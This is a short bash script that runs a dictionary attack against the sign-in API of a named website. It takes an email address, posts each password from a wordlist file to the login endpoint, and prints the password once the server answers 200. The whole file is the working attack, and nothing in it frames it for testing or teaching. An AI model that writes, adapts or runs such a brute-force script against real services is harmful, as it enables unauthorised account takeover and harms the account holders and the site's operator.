#!/bin/bash

read -p "enter a email :: " em


while read -r password; do

status_code=$(curl -s -o /dev/null -w "%{http_code}" -X POST https://varitywire.com/api/auth/signin \
  -H "Content-Type: application/json" \
  -d "{\"email\":\"$em\",\"password\":\"$password\"}")


if [ "$status_code" == 200 ]; then

    echo "password found"
    echo "$password"
    break
else
    echo "password try $password.."
    echo "site res :: $status_code"
    body=$(echo "$status_code" | tail -n 1)
   echo "---------------------------"
    echo "$body"
fi

done < password.txt



